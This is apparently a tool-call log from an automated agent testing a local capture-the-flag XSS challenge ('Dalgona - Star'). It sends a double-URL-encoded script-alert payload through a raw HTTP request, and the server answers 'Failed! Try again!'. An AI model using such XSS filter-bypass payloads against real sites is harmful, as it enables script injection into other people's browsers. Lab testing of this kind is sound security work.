# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: bypass_url_double_encoding
- **Call ID**: 3IdSI3kMBVSRUVCWPxY6w0oExul

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
method: GET
packet: |
    GET /page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E HTTP/1.1
    Host: 127.0.0.1:32785
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Accept: text/html,application/xhtml+xml
redirect-times: 3
show-request: "no"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32785/page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E (https=false)
[info] request packet (286 bytes):
GET /page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Accept: text/html,application/xhtml+xml


[info] remote 127.0.0.1:32785 is open
[info] dns: 202ns, connect: 216.954µs, server: 190.297292ms, total: 191.718333ms
[info] response: HTTP/1.0 200 OK (body size: 955)
[info] response packet [size:1110] saved to /home/djx/yakit-projects/temp/http-response-1477160569.txt
[info] response packet (1110 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 12:27:48 GMT
Content-Length: 955


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    %3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
